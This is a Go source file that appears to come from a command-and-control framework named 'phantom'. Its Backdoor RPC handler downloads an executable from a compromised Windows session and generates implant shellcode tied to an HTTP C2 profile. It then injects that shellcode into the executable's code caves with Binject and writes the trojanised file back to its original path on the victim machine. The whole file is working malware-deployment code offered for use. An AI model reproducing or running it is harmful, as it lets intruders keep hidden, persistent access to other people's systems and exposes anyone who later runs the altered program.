package rpc


import (
	"context"
	"fmt"
	"os"

	"github.com/Binject/binjection/bj"
	"github.com/cryptdefender3232/phantom/protobuf/clientpb"
	"github.com/cryptdefender3232/phantom/protobuf/commonpb"
	"github.com/cryptdefender3232/phantom/protobuf/phantompb"
	"github.com/cryptdefender3232/phantom/server/codenames"
	"github.com/cryptdefender3232/phantom/server/core"
	"github.com/cryptdefender3232/phantom/server/db"
	"github.com/cryptdefender3232/phantom/server/generate"
	"github.com/cryptdefender3232/phantom/util"
	"github.com/cryptdefender3232/phantom/util/encoders"
	"google.golang.org/grpc/codes"
	"google.golang.org/grpc/status"
)

func (rpc *Server) Backdoor(ctx context.Context, req *clientpb.BackdoorReq) (*clientpb.Backdoor, error) {
	resp := &clientpb.Backdoor{}
	if req == nil || req.Request == nil {
		return resp, ErrMissingRequestField
	}

	var (
		name string
		err  error
	)

	if req.Name == "" {
		name, err = codenames.GetCodename()
		if err != nil {
			return nil, rpcError(err)
		}
	} else if err := util.AllowedName(name); err != nil {
		return nil, status.Error(codes.InvalidArgument, err.Error())
	} else {
		name = req.Name
	}

	session := core.Sessions.Get(req.Request.SessionID)
	if session == nil {
		return nil, ErrInvalidSessionID
	}
	if session.OS != "windows" {
		return nil, status.Error(codes.InvalidArgument, fmt.Sprintf("%s is currently not supported", session.OS))
	}
	download, err := rpc.Download(context.Background(), &phantompb.DownloadReq{
		Request: &commonpb.Request{
			SessionID: session.ID,
			Timeout:   req.Request.Timeout,
		},
		Path: req.FilePath,
	})
	if err != nil {
		return nil, rpcError(err)
	}
	if download.Encoder == "gzip" {
		download.Data, err = new(encoders.Gzip).Decode(download.Data)
		if err != nil {
			return nil, rpcError(err)
		}
	}

	profiles, err := rpc.ImplantProfiles(context.Background(), &commonpb.Empty{})
	if err != nil {
		return nil, rpcError(err)
	}
	var p *clientpb.ImplantProfile
	for _, prof := range profiles.Profiles {
		if prof.Name == req.ProfileName {
			p = prof
		}
	}
	if p.GetName() == "" {
		return nil, status.Error(codes.InvalidArgument, fmt.Sprintf("no profile found for name %s", req.ProfileName))
	}

	if p.Config.Format != clientpb.OutputFormat_SHELLCODE {
		return nil, status.Error(codes.InvalidArgument, "please select a profile targeting a shellcode format")
	}

	build, err := generate.GenerateConfig(name, p.Config)
	if err != nil {
		return nil, rpcError(err)
	}

	httpC2Config, err := db.LoadHTTPC2ConfigByName(p.Config.HTTPC2ConfigName)
	if err != nil {
		return nil, rpcError(err)
	}

	fPath, err := generate.PhantomShellcode(name, build, p.Config, httpC2Config.ImplantConfig)
	if err != nil {
		return nil, rpcError(err)
	}
	shellcode, err := os.ReadFile(fPath)
	if err != nil {
		return nil, rpcError(err)
	}
	bjConfig := &bj.BinjectConfig{
		CodeCaveMode: true,
	}
	newFile, err := bj.Binject(download.Data, shellcode, bjConfig)
	if err != nil {
		return nil, rpcError(err)
	}
	uploadGzip, _ := new(encoders.Gzip).Encode(newFile)
	upload, err := rpc.Upload(context.Background(), &phantompb.UploadReq{
		Encoder: "gzip",
		Data:    uploadGzip,
		Path:    req.FilePath,
		Request: &commonpb.Request{
			SessionID: session.ID,
			Timeout:   req.Request.Timeout,
		},
	})
	if err != nil {
		return nil, rpcError(err)
	}

	if upload.Response != nil && upload.Response.Err != "" {
		return nil, status.Error(codes.FailedPrecondition, upload.Response.Err)
	}

	return resp, nil
}
